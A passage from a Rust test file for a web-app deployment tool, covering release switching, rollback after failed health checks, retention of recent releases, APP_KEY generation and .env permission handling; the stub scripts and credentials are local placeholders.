    /// Builds `artifacts/<sha>.tar.gz` holding the app, `public/` and, for Rust, the views.
    fn artifact(&self, sha: &str, runtime: Runtime, with_binary: bool) -> Release {
        let staging = self.root.join("staging").join(sha);
        std::fs::create_dir_all(staging.join("public/build")).unwrap();
        std::fs::write(staging.join("public/build/app.js"), sha).unwrap();
        if runtime == Runtime::Rust {
            std::fs::create_dir_all(staging.join("resources/views")).unwrap();
            std::fs::write(staging.join("resources/views/app.html"), "<div id=app></div>").unwrap();
        }
        if with_binary {
            let app = format!(
                "#!/bin/sh\necho \"{sha} $*\" >> '{log}'\n\
                 case \"$1\" in\n\
                   migrate) while [ -f '{wait}' ]; do sleep 0.05; done; [ -f '{fail}' ] && {{ echo 'SQLSTATE[42P01]' >&2; exit 1; }} ;;\n\
                   key:generate) echo 'base64:dGVzdC1rZXktMzItYnl0ZXMtbG9uZy1lbm91Z2g=' ;;\n\
                   schedule:interrupt|queue:restart) [ -f '{signals}' ] && {{ echo 'cache store `null` keeps nothing' >&2; exit 1; }} ;;\n\
                 esac\nexit 0\n",
                log = self.root.join("log").display(),
                fail = self.root.join("fail-migrate").display(),
                wait = self.root.join("wait-migrate").display(),
                signals = self.root.join("fail-signals").display(),
            );
            write_exec(&staging.join("example-app"), &app);
        }
        let artifact = self.root.join("artifacts").join(format!("{sha}.tar.gz"));
        let status = std::process::Command::new("tar")
            .arg("-czf")
            .arg(&artifact)
            .arg("-C")
            .arg(&staging)
            .arg(".")
            .status()
            .unwrap();
        assert!(status.success());
        Release {
            sha: sha.into(),
            artifact_url: Some(format!("file://{}", artifact.display())),
            build_id: None,
            artifact_sha256: None,
        }
    }

    fn plan(&self, runtime: Runtime, release: Release, options: DeployOptions) -> DeployPlan {
        self.plan_as("ubuntu", runtime, release, options)
    }

    fn plan_as(&self, user: &str, runtime: Runtime, release: Release, options: DeployOptions) -> DeployPlan {
        DeployPlan::build(&server(user), self.site(runtime), release, options, true).unwrap()
    }

    fn current(&self) -> String {
        std::fs::read_link(self.root.join("site/current"))
            .unwrap()
            .display()
            .to_string()
    }

    fn releases(&self) -> Vec<String> {
        let mut names: Vec<String> = std::fs::read_dir(self.root.join("site/releases"))
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .filter(|name| !name.starts_with('.'))
            .collect();
        names.sort();
        names
    }

    fn log(&self) -> String {
        std::fs::read_to_string(self.root.join("log")).unwrap_or_default()
    }
}

impl Drop for Lab {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

fn write_exec(path: &Path, contents: &str) {
    crate::runner::write_program(path, contents).unwrap();
}

fn sha(n: usize) -> String {
    format!("{n:07x}abcdef")
}

/// With a second key behind it, the app reads another one than before.
#[tokio::test]
async fn a_deploy_makes_a_key_only_when_no_line_gives_one() {
    let lab = Lab::new("one-key");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let env = lab.root.join("site/shared/.env");
    for (n, (line, makes)) in [
        ("export APP_KEY=base64:b2xk", false),
        ("  APP_KEY = base64:b2xk", false),
        ("APP_KEY='base64:b2xk' # production", false),
        ("'APP_KEY'=base64:b2xk", false),
        ("APP_KEY=#b2xk", false),
        ("APP_KEY=\" # b2xk\"", false),
        ("export APP_KEY=", true),
        ("export APP_KEY= # run key:generate", true),
        ("APP_KEY=\"\" # run key:generate", true),
        ("# APP_KEY=base64:b2xk", true),
        ("MY_APP_KEY=base64:b2xk", true),
    ]
    .into_iter()
    .enumerate()
    {
        let old = format!("APP_ENV=production\n{line}\n");
        std::fs::write(&env, &old).unwrap();
        let release = lab.artifact(&sha(n + 1), Runtime::Rust, true);
        let plan = lab.plan(Runtime::Rust, release, fast());
        let outcome = run_deploy(&plan, &runner, &health, &mut |_| {}).await;
        assert!(
            matches!(outcome, DeployOutcome::Succeeded { .. }),
            "{line}: {outcome:?}"
        );
        let now = std::fs::read_to_string(&env).unwrap();
        if makes {
            assert!(
                now.ends_with("\nAPP_KEY=base64:dGVzdC1rZXktMzItYnl0ZXMtbG9uZy1lbm91Z2g=\n"),
                "{now}"
            );
            assert!(!now.contains("export"), "{now}");
        } else {
            assert_eq!(now, old);
        }
    }
}

#[tokio::test]
async fn real_scripts_deploy_link_switch_and_keep_5_releases() {
    let lab = Lab::new("keep5");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    for n in 1..=7 {
        let release = lab.artifact(&sha(n), Runtime::Rust, true);
        let plan = lab.plan(Runtime::Rust, release, fast());
        let mut lines = Vec::new();
        let outcome = run_deploy(&plan, &runner, &health, &mut |e| lines.push(e)).await;
        let expected_previous = (n > 1).then(|| sha(n - 1));
        assert_eq!(
            outcome,
            DeployOutcome::Succeeded {
                sha: sha(n),
                previous: expected_previous
            },
            "deploy {n}: {lines:#?}"
        );
        assert_eq!(lab.current(), format!("releases/{}", sha(n)));
        // Distinct modification times keep the "newest 5" order unambiguous.
        tokio::time::sleep(Duration::from_millis(20)).await;
    }

    let kept = lab.releases();
    assert_eq!(kept, (3..=7).map(sha).collect::<Vec<_>>());

    let release = lab.root.join("site/current");
    assert!(release.join("example-app").is_file());
    assert!(release.join("resources/views/app.html").is_file());
    assert_eq!(
        std::fs::read_link(release.join("storage")).unwrap(),
        lab.root.join("site/shared/storage")
    );
    assert_eq!(
        std::fs::read_link(release.join(".env")).unwrap(),
        lab.root.join("site/shared/.env")
    );

    // APP_KEY was generated once, on the first deploy, and the file is private.
    let env = std::fs::read_to_string(lab.root.join("site/shared/.env")).unwrap();
    assert_eq!(env.matches("APP_KEY=").count(), 1, "{env}");
    assert!(env.contains("APP_KEY=base64:dGVzdC1rZXktMzItYnl0ZXMtbG9uZy1lbm91Z2g="));
    assert!(env.contains("APP_ENV=production"));
    use std::os::unix::fs::PermissionsExt;
    let release_mode = std::fs::metadata(&release).unwrap().permissions().mode();
    assert_eq!(release_mode & 0o777, 0o750);
    let mode = std::fs::metadata(lab.root.join("site/shared/.env"))
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600);

    let log = lab.log();
    assert_eq!(log.matches("key:generate --show").count(), 1, "{log}");
    assert_eq!(log.matches("migrate --force").count(), 7);
    assert_eq!(log.matches("schedule:interrupt").count(), 7);
    assert_eq!(
        log.matches("systemctl restart site-web.service site-worker@1.service")
            .count(),
        7
    );
    assert!(!log.contains("queue:restart"));
}

#[tokio::test]
async fn builds_that_never_went_live_do_not_push_out_good_releases() {
    let lab = Lab::new("never-live");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let deploy = async |n: usize, health: &FakeHealthChecker| {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        let outcome = run_deploy(&plan, &runner, health, &mut |_| {}).await;
        // Distinct modification times keep the order unambiguous.
        tokio::time::sleep(Duration::from_millis(20)).await;
        outcome
    };
    let not_live = |n: usize| lab.root.join("site/releases").join(sha(n)).join(".sokmo-not-live");
    for n in 1..=2 {
        assert!(matches!(deploy(n, &health).await, DeployOutcome::Succeeded { .. }));
        assert!(!not_live(n).exists());
    }

    let fail = lab.root.join("fail-migrate");
    std::fs::write(&fail, "").unwrap();
    for n in 3..=8 {
        assert!(matches!(
            deploy(n, &health).await,
            DeployOutcome::Failed { step: "migrate", .. }
        ));
        assert!(not_live(n).exists());
        let kept = lab.releases();
        assert!(kept.len() <= 4, "{kept:?}");
        assert!(kept.contains(&sha(1)) && kept.contains(&sha(2)) && kept.contains(&sha(n)));
    }

    std::fs::remove_file(&fail).unwrap();
    assert!(matches!(deploy(9, &health).await, DeployOutcome::Succeeded { .. }));
    assert_eq!(lab.releases(), [1, 2, 8, 9].map(sha));

    // Taken back after a failed health check: it counts as never live again.
    let down = FakeHealthChecker::always(502);
    assert!(matches!(deploy(10, &down).await, DeployOutcome::RolledBack { .. }));
    assert_eq!(lab.current(), format!("releases/{}", sha(9)));
    assert!(not_live(10).exists() && !not_live(9).exists());

    // The five kept ones are counted without it, and only the newest of the others stays.
    for n in 11..=13 {
        assert!(matches!(deploy(n, &health).await, DeployOutcome::Succeeded { .. }));
    }
    assert_eq!(lab.releases(), [2, 9, 10, 11, 12, 13].map(sha));

    // A second try needs no download, and makes a good release of it.
    std::fs::remove_file(lab.root.join("artifacts").join(format!("{}.tar.gz", sha(10)))).unwrap();
    let mut again = lab.artifact(&sha(10), Runtime::Rust, true);
    again.artifact_url = None;
    let plan = lab.plan(Runtime::Rust, again, fast());
    assert!(matches!(
        run_deploy(&plan, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));
    assert!(!not_live(10).exists());
}

/// Whoever opened a page before a deploy clicks on, and the page asks for the scripts it was built with.
#[tokio::test]
async fn an_open_page_still_finds_its_scripts_after_a_deploy() {
    let lab = Lab::new("open-page");
    let runner = lab.runner();
    // Each build has a script of its own, one that is the same in all, and one without a hash.
    let deploy = async |n: usize, status: u16| {
        let assets = lab.root.join("staging").join(sha(n)).join("public/build/assets");
        std::fs::create_dir_all(assets.join("deep")).unwrap();
        for (name, text) in [
            (format!("page-{n:08}.js"), format!("page {n}")),
            (format!("page-{n:08}.js.map"), format!("map {n}")),
            ("vendor-C9-fZCjQ.js".to_owned(), "vendor".to_owned()),
            ("app.js".to_owned(), format!("app {n}")),
            (format!("only{n}.js"), format!("no hash {n}")),
            (format!("deep/page-{n:08}.js"), "deep".to_owned()),
        ] {
            std::fs::write(assets.join(name), text).unwrap();
        }
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        let outcome = run_deploy(&plan, &runner, &FakeHealthChecker::always(status), &mut |_| {}).await;
        tokio::time::sleep(Duration::from_millis(20)).await;
        outcome
    };
    let read = |name: &str| std::fs::read_to_string(lab.root.join("site/current/public/build/assets").join(name)).ok();
    let has = |n: usize| read(&format!("page-{n:08}.js")) == Some(format!("page {n}"));

    for n in 1..=3 {
        assert!(matches!(deploy(n, 200).await, DeployOutcome::Succeeded { .. }));
    }
    assert!((1..=3).all(has));
    assert_eq!(read("page-00000001.js.map").as_deref(), Some("map 1"));
    assert_eq!(read("vendor-C9-fZCjQ.js").as_deref(), Some("vendor"));
    // Without a hash, the name says nothing about the content.
    assert_eq!(read("app.js").as_deref(), Some("app 3"));
    assert_eq!(read("only1.js"), None);
    // A link takes no space.
    use std::os::unix::fs::MetadataExt;
    let file = |n: usize| {
        let release = lab.root.join("site/releases").join(sha(n));
        std::fs::metadata(release.join("public/build/assets/page-00000001.js")).unwrap()
    };
    assert_eq!(file(1).ino(), file(3).ino());

    // A release that was taken back leaves nothing in the one that serves.
    assert!(matches!(deploy(4, 502).await, DeployOutcome::RolledBack { .. }));
    assert_eq!(lab.current(), format!("releases/{}", sha(3)));
    assert!((1..=3).all(has) && !has(4));

    // Files are not handed on, so those of a release that is gone go too.
    for n in 5..=9 {
        assert!(matches!(deploy(n, 200).await, DeployOutcome::Succeeded { .. }));
    }
    assert_eq!(lab.releases(), [4, 5, 6, 7, 8, 9].map(sha));
    assert!((5..=9).all(has));
    assert!(![1, 2, 4].into_iter().any(has));
    assert!(matches!(deploy(10, 200).await, DeployOutcome::Succeeded { .. }));
    assert!((5..=10).all(has) && !has(3));

    // Going back keeps the way for the pages of the release that was live.
    let plan = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &sha(6), fast()).unwrap();
    assert!(matches!(
        run_rollback(&plan, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await,
        RollbackOutcome::Succeeded { .. }
    ));
    assert_eq!(read("app.js").as_deref(), Some("app 6"));
    assert!((6..=10).all(has));
    // It had the files of the second one, whose release is gone.
    assert!(!has(2) && !has(3));
}

/// The compressed file of another build would be sent in place of the new script.
#[tokio::test]
async fn an_older_file_never_stands_in_for_a_new_one() {
    let lab = Lab::new("older-files");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let at = |place: &str, n: usize| lab.root.join(place).join(sha(n)).join("public/build/assets");
    let deploy = async |n: usize, files: &[(&str, &str)]| {
        for (name, text) in files {
            std::fs::create_dir_all(at("staging", n)).unwrap();
            std::fs::write(at("staging", n).join(name), text).unwrap();
        }
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        let outcome = run_deploy(&plan, &runner, &health, &mut |_| {}).await;
        assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
        tokio::time::sleep(Duration::from_millis(20)).await;
    };
    let read = |n: usize, name: &str| std::fs::read_to_string(at("site/releases", n).join(name)).ok();

    // "settings" looks like a hash.
    let old = [
        ("app-settings.js", "old"),
        ("app-settings.js.gz", "old, packed"),
        ("chunk-Ab12Cd34.js", "chunk"),
        ("chunk-Ab12Cd34.js.gz", "chunk, packed"),
    ];
    deploy(1, &old).await;
    deploy(2, &[("app-settings.js", "new")]).await;
    assert_eq!(read(2, "app-settings.js").as_deref(), Some("new"));
    assert_eq!(read(2, "app-settings.js.gz"), None);
    assert_eq!(read(2, "chunk-Ab12Cd34.js.gz").as_deref(), Some("chunk, packed"));

    // A switch that was cut off can leave the mark on the live release. Its pages are open all the same.
    std::fs::write(lab.root.join("site/current/.sokmo-not-live"), "").unwrap();
    // This build has no scripts at all.
    deploy(3, &[]).await;
    assert_eq!(read(3, "app-settings.js").as_deref(), Some("new"));
    assert_eq!(read(3, "chunk-Ab12Cd34.js").as_deref(), Some("chunk"));

    // Nothing is written through a link.
    let elsewhere = lab.root.join("elsewhere");
    std::fs::create_dir_all(&elsewhere).unwrap();
    std::fs::create_dir_all(at("staging", 4).parent().unwrap()).unwrap();
    std::os::unix::fs::symlink(&elsewhere, at("staging", 4)).unwrap();
    deploy(4, &[]).await;
    assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0);
}

#[tokio::test]
async fn a_release_that_is_taken_back_pushes_out_no_good_one() {
    let lab = Lab::new("taken-back");
    let runner = lab.runner();
    let deploy = async |n: usize, status: u16| {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        let outcome = run_deploy(&plan, &runner, &FakeHealthChecker::always(status), &mut |_| {}).await;
        tokio::time::sleep(Duration::from_millis(20)).await;
        outcome
    };
    for n in 1..=5 {
        assert!(matches!(deploy(n, 200).await, DeployOutcome::Succeeded { .. }));
    }
    for n in [6, 7] {
        assert!(matches!(deploy(n, 502).await, DeployOutcome::RolledBack { .. }));
        let kept = lab.releases();
        assert!((1..=5).all(|good| kept.contains(&sha(good))), "{kept:?}");
    }
    assert!(matches!(deploy(8, 200).await, DeployOutcome::Succeeded { .. }));
    assert_eq!(lab.releases(), [2, 3, 4, 5, 7, 8].map(sha));
}

/// It went live and stayed because of the server, or its folder is from before the mark.
#[tokio::test]
async fn a_release_that_never_worked_is_not_one_of_the_good_ones() {
    let lab = Lab::new("never-worked");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let deploy = async |n: usize, never_worked: Vec<String>| {
        let options = DeployOptions { never_worked, ..fast() };
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), options);
        let outcome = run_deploy(&plan, &runner, &health, &mut |_| {}).await;
        tokio::time::sleep(Duration::from_millis(20)).await;
        assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
    };
    for n in 1..=5 {
        deploy(n, vec![]).await;
    }
    deploy(6, vec![]).await;
    assert_eq!(lab.releases(), [2, 3, 4, 5, 6].map(sha));
    // 6 did not work after all. Neither did 9, and that one is gone already.
    deploy(7, vec![sha(6), sha(9)]).await;
    assert_eq!(lab.releases(), [2, 3, 4, 5, 6, 7].map(sha));
    let options = DeployOptions {
        never_worked: vec![sha(6)],
        ..fast()
    };
    let back = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &sha(5), options).unwrap();
    let outcome = run_rollback(&back, &runner, &health, &mut |_| {}).await;
    assert!(matches!(outcome, RollbackOutcome::Succeeded { .. }), "{outcome:?}");
    assert!(
        [2, 3, 4, 5, 7]
            .map(sha)
            .iter()
            .all(|good| lab.releases().contains(good))
    );
}

/// `current` leads to the new release, and nobody knows whether anything runs it. The old process can still
/// answer, also when the agent refused the restart.
#[tokio::test(start_paused = true)]
async fn a_restart_that_the_server_never_confirmed_leaves_the_release_unknown() {
    for (restart, answers) in [
        (FakeResponse::exit(255).stderr("Connection closed by remote host"), None),
        (FakeResponse::exit(1).stderr("Unmanaged or modified file"), None),
        (FakeResponse::exit(1).stderr("Job failed"), Some(false)),
    ] {
        let runner = fake_server();
        runner.on_key("deploy.restart", restart.clone());
        runner.on_key(
            "deploy.rollback",
            FakeResponse::exit(1).stderr("No space left on device"),
        );
        let outcome = run_deploy(
            &plan(Runtime::Rust),
            &runner,
            &FakeHealthChecker::always(200),
            &mut |_| {},
        )
        .await;
        assert!(
            matches!(
                &outcome,
                DeployOutcome::Failed {
                    live: LiveRelease::Unknown,
                    ..
                }
            ),
            "{outcome:?}"
        );

        let runner = FakeRunner::new();
        runner.on_key(
            "deploy.switch",
            FakeResponse::ok()
                .stdout(format!("sokmo:previous={NEW}"))
                .stdout("sokmo:switched"),
        );
        runner.on_key("deploy.restart", restart);
        let back = RollbackPlan::new(&server("ubuntu"), site(Runtime::Rust), OLD, fast()).unwrap();
        let health = FakeHealthChecker::always(if answers.is_none() { 200 } else { 503 });
        let outcome = run_rollback(&back, &runner, &health, &mut |_| {}).await;
        assert!(
            matches!(&outcome, RollbackOutcome::Failed { step: "restart", interrupted: true, restored_healthy, .. } if *restored_healthy == answers),
            "{outcome:?}"
        );
    }
}

/// The server can have done all of a switch when the connection ends before its first line, or before the
/// last one. After the last one, the apps still run the release before.
#[tokio::test(start_paused = true)]
async fn a_switch_that_the_server_never_confirmed_leaves_the_release_unknown() {
    let gone = || FakeResponse::exit(255).stderr("Connection closed by remote host");
    for switch in [
        gone(),
        // The panel's own ssh was ended.
        FakeResponse::killed(),
        gone().stdout("sokmo:previous="),
        gone().stdout("sokmo:previous=").stdout("sokmo:switched"),
    ] {
        let runner = FakeRunner::new();
        runner.on_key("deploy.switch", switch.clone());
        let mut events = Vec::new();
        let outcome = run_deploy(
            &plan(Runtime::Rust),
            &runner,
            &FakeHealthChecker::always(200),
            &mut |event| events.push(event),
        )
        .await;
        assert!(
            matches!(
                &outcome,
                DeployOutcome::Failed {
                    step: "switch",
                    live: LiveRelease::Unknown,
                    ..
                }
            ),
            "{outcome:?}"
        );

        let runner = FakeRunner::new();
        runner.on_key("deploy.switch", switch);
        let back = RollbackPlan::new(&server("ubuntu"), site(Runtime::Rust), OLD, fast()).unwrap();
        let outcome = run_rollback(&back, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await;
        assert!(
            matches!(
                &outcome,
                RollbackOutcome::Failed {
                    step: "switch",
                    interrupted: true,
                    restored_healthy: None,
                    ..
                }
            ),
            "{outcome:?}"
        );
        assert_eq!(
            runner.keys(),
            ["deploy.switch"],
            "nothing was restarted, so an answer says nothing"
        );
    }

    // An error of its own is an answer.
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::exit(1).stderr("Release was not complete"),
    );
    let back = RollbackPlan::new(&server("ubuntu"), site(Runtime::Rust), OLD, fast()).unwrap();
    let outcome = run_rollback(&back, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert!(
        matches!(
            &outcome,
            RollbackOutcome::Failed {
                switched: false,
                interrupted: false,
                ..
            }
        ),
        "{outcome:?}"
    );
}

/// Each part of the step can use all of its own time, after it waited for its turn.
#[test]
fn the_migrate_step_of_a_php_site_has_the_time_of_its_three_commands() {
    let time = |runtime| {
        let plan = DeployPlan::new(&server("sokmo"), site(runtime), release(NEW), DeployOptions::default()).unwrap();
        plan.command("migrate").unwrap().timeout
    };
    assert_eq!(time(Runtime::Rust), Duration::from_secs(900));
    assert_eq!(time(Runtime::Php), Duration::from_secs(900 + 300 + 300 + 120));
}

/// The agent lets each of these run for its own time, and the panel must not give up before.
#[test]
fn the_check_and_the_caching_of_a_php_release_have_the_time_that_the_agent_gives_them() {
    let options = DeployOptions::default;
    let plan = |runtime| DeployPlan::new(&server("sokmo"), site(runtime), release(NEW), options()).unwrap();
    let (rust, php) = (plan(Runtime::Rust), plan(Runtime::Php));
    let seconds = Duration::from_secs;
    let link = |plan: &DeployPlan| plan.command("link_shared").unwrap().timeout;
    assert_eq!(link(&php), link(&rust) + seconds(300));
    // Its worker may need 180 seconds to stop, and another command of the site 50 to end.
    let back = |plan: &DeployPlan| plan.rollback_command(OLD).unwrap().timeout;
    assert_eq!(back(&rust), seconds(230));
    assert_eq!(back(&php), seconds(230 + 300 + 300));

    let chosen = |runtime| {
        let plan = RollbackPlan::new(&server("sokmo"), site(runtime), OLD, options()).unwrap();
        plan.commands[0].timeout
    };
    assert_eq!(chosen(Runtime::Php), chosen(Runtime::Rust) + seconds(300 + 300));
    let interrupt = |runtime| {
        let plan = RollbackPlan::new(&server("sokmo"), site(runtime), OLD, options()).unwrap();
        let command = plan
            .commands
            .iter()
            .find(|command| command.key == "deploy.schedule_interrupt");
        command.unwrap().timeout
    };
    assert_eq!(interrupt(Runtime::Php), interrupt(Runtime::Rust) + seconds(300));
}

/// The way back of a failed deploy is a switch too.
#[tokio::test(start_paused = true)]
async fn a_way_back_that_the_server_never_confirmed_leaves_the_release_unknown() {
    let runner = fake_server();
    runner.on_key(
        "deploy.rollback",
        FakeResponse::exit(255).stderr("Connection closed by remote host"),
    );
    let outcome = run_deploy(
        &plan(Runtime::Rust),
        &runner,
        &FakeHealthChecker::always(503),
        &mut |_| {},
    )
    .await;
    assert!(
        matches!(
            &outcome,
            DeployOutcome::Failed {
                step: "health_check",
                live: LiveRelease::Unknown,
                ..
            }
        ),
        "{outcome:?}"
    );
}

/// A switch that was cut off can leave the mark on the live release.
#[tokio::test]
async fn the_live_release_and_the_one_before_it_stay_even_with_the_mark() {
    let lab = Lab::new("marked-live");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let deploy = async |n: usize| {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        let outcome = run_deploy(&plan, &runner, &health, &mut |_| {}).await;
        tokio::time::sleep(Duration::from_millis(20)).await;
        outcome
    };
    let fail = lab.root.join("fail-migrate");
    assert!(matches!(deploy(1).await, DeployOutcome::Succeeded { .. }));
    std::fs::write(lab.root.join("site/current/.sokmo-not-live"), "").unwrap();
    std::fs::write(&fail, "").unwrap();
    for n in 2..=4 {
        assert!(matches!(deploy(n).await, DeployOutcome::Failed { .. }));
        assert!(lab.releases().contains(&sha(1)));
    }
    std::fs::remove_file(&fail).unwrap();
    assert!(matches!(deploy(5).await, DeployOutcome::Succeeded { .. }));
    assert_eq!(lab.releases(), [1, 4, 5].map(sha));
}

#[tokio::test]
async fn real_scripts_keep_current_when_migrate_fails() {
    let lab = Lab::new("migrate");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let first = lab.plan(Runtime::Go, lab.artifact(&sha(1), Runtime::Go, true), fast());
    assert!(matches!(
        run_deploy(&first, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));
    assert!(lab.log().contains("queue:restart"));

    std::fs::write(lab.root.join("fail-migrate"), "").unwrap();
    let second = lab.plan(Runtime::Go, lab.artifact(&sha(2), Runtime::Go, true), fast());
    let outcome = run_deploy(&second, &runner, &health, &mut |_| {}).await;
    let DeployOutcome::Failed { step, reason, live, .. } = outcome else {
        panic!("expected a failure")
    };
    assert_eq!((step, live), ("migrate", LiveRelease::Unchanged));
    assert!(reason.contains("SQLSTATE[42P01]"), "{reason}");
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
}

/// Takes the read rights of `shared/.env` away, and says whether that keeps this user out. Root reads all.
fn env_is_unreadable(lab: &Lab) -> bool {
    use std::os::unix::fs::PermissionsExt;
    let env = lab.root.join("site/shared/.env");
    std::fs::set_permissions(&env, std::fs::Permissions::from_mode(0o000)).unwrap();
    std::fs::read(&env).is_err()
}

/// What stands in `shared/` after a deploy that could not read `.env`.
fn shared_after(lab: &Lab) -> (String, Vec<String>) {
    use std::os::unix::fs::PermissionsExt;
    let shared = lab.root.join("site/shared");
    let env = shared.join(".env");
    std::fs::set_permissions(&env, std::fs::Permissions::from_mode(0o600)).unwrap();
    (std::fs::read_to_string(env).unwrap(), hidden_entries(&shared))
}

const LIVE_ENV: &str = "APP_KEY=base64:b2xkLWtleQ==\nDB_PASSWORD=example-password\n";
const UNREADABLE_ENV: &str = "Sokmo cannot read shared/.env as the site's user. Check who owns the file.";

#[tokio::test]
async fn real_scripts_never_replace_an_env_they_cannot_read() {
    let lab = Lab::new("unreadable-env");
    std::fs::write(lab.root.join("site/shared/.env"), LIVE_ENV).unwrap();
    if !env_is_unreadable(&lab) {
        return;
    }
    let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(1), Runtime::Rust, true), fast());
    let outcome = run_deploy(&plan, &lab.runner(), &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert_eq!(shared_after(&lab), (LIVE_ENV.to_owned(), vec![".env".to_owned()]));
    let DeployOutcome::Failed { step, reason, live, .. } = outcome else {
        panic!("expected a failure")
    };
    assert_eq!((step, live), ("link_shared", LiveRelease::Unchanged));
    assert!(reason.contains(UNREADABLE_ENV), "{reason}");
    assert!(!lab.log().contains("key:generate"));
}

#[tokio::test]
async fn real_scripts_roll_back_when_the_health_check_fails() {
    let lab = Lab::new("rollback");
    let runner = lab.runner();
    let fast = fast();
    let first = lab.plan(Runtime::Rust, lab.artifact(&sha(1), Runtime::Rust, true), fast.clone());
    let up = FakeHealthChecker::always(200);
    assert!(matches!(
        run_deploy(&first, &runner, &up, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));

    let second = lab.plan(Runtime::Rust, lab.artifact(&sha(2), Runtime::Rust, true), fast);
    let down = FakeHealthChecker::always(502);
    let outcome = run_deploy(&second, &runner, &down, &mut |_| {}).await;
    assert!(matches!(outcome, DeployOutcome::RolledBack {
        step: "health_check", restored_healthy: false, reason, restored, ..
    } if reason.contains("answered 502") && restored == sha(1)));
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
    // Restarted for the deploy, then again for the rollback.
    assert_eq!(lab.log().matches("systemctl restart").count(), 3);
    // The failed release stays on the server for inspection.
    assert_eq!(lab.releases(), [sha(1), sha(2)]);
}

#[tokio::test]
async fn real_scripts_never_switch_to_an_incomplete_release() {
    let lab = Lab::new("incomplete");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let first = lab.plan(Runtime::Rust, lab.artifact(&sha(1), Runtime::Rust, true), fast());
    assert!(matches!(
        run_deploy(&first, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));

    let broken = lab.plan(Runtime::Rust, lab.artifact(&sha(2), Runtime::Rust, false), fast());
    let outcome = run_deploy(&broken, &runner, &health, &mut |_| {}).await;
    let DeployOutcome::Failed { step, reason, live, .. } = outcome else {
        panic!("expected a failure")
    };
    assert_eq!((step, live), ("download", LiveRelease::Unchanged));
    assert!(reason.contains("no file named example-app"), "{reason}");
    assert_eq!(lab.releases(), [sha(1)]);
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));

    // A missing artifact fails the download too.
    let missing = Release {
        sha: sha(3),
        artifact_url: Some(format!("file://{}", lab.root.join("artifacts/nope.tar.gz").display())),
        build_id: None,
        artifact_sha256: None,
    };
    let plan = lab.plan(Runtime::Rust, missing, fast());
    let outcome = run_deploy(&plan, &runner, &health, &mut |_| {}).await;
    assert!(
        matches!(outcome, DeployOutcome::Failed { step: "download", .. }),
        "{outcome:?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
}

#[tokio::test]
async fn real_scripts_unpack_a_github_artifact_zip() {
    if std::process::Command::new("zip").arg("-v").output().is_err() {
        eprintln!("zip is not installed; skipping");
        return;
    }
    let lab = Lab::new("zip");
    let tarball = lab.artifact(&sha(1), Runtime::Rust, true);
    let tar_path = tarball
        .artifact_url
        .as_ref()
        .unwrap()
        .trim_start_matches("file://")
        .to_owned();
    // GitHub wraps uploads in a zip; the Actions template puts one tarball inside.
    let zip_path = lab.root.join("artifacts/release.zip");
    let status = std::process::Command::new("zip")
        .arg("-j")
        .arg("-q")
        .arg(&zip_path)
        .arg(&tar_path)
        .status()
        .unwrap();
    assert!(status.success());
    let release = Release {
        sha: sha(1),
        artifact_url: Some(format!("file://{}", zip_path.display())),
        build_id: None,
        artifact_sha256: None,
    };
    let plan = lab.plan(Runtime::Rust, release, fast());
    let outcome = run_deploy(&plan, &lab.runner(), &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
    assert!(lab.root.join("site/current/example-app").is_file());

    // Redeploying the same sha reuses the complete release instead of downloading again.
    let mut events = Vec::new();
    let again = run_deploy(&plan, &lab.runner(), &FakeHealthChecker::always(200), &mut |e| {
        events.push(e)
    })
    .await;
    assert!(
        matches!(again, DeployOutcome::Succeeded { previous: None, .. }),
        "{again:?}"
    );
    assert!(
        events
            .iter()
            .any(|e| matches!(e, StepEvent::Output { line, .. } if line.text.contains("already on the server")))
    );
}

#[tokio::test]
async fn real_scripts_report_what_built_the_release_only_when_it_says_so_plainly() {
    let lab = Lab::new("built-with");
    let mut n = 0;
    let mut deploy = async |write: &dyn Fn(&Path), times: usize| {
        n += 1;
        let staging = lab.root.join("staging").join(sha(n));
        std::fs::create_dir_all(&staging).unwrap();
        write(&staging.join(".sokmo-built-with"));
        let plan = lab.plan(Runtime::Go, lab.artifact(&sha(n), Runtime::Go, true), fast());
        let mut reported = Vec::new();
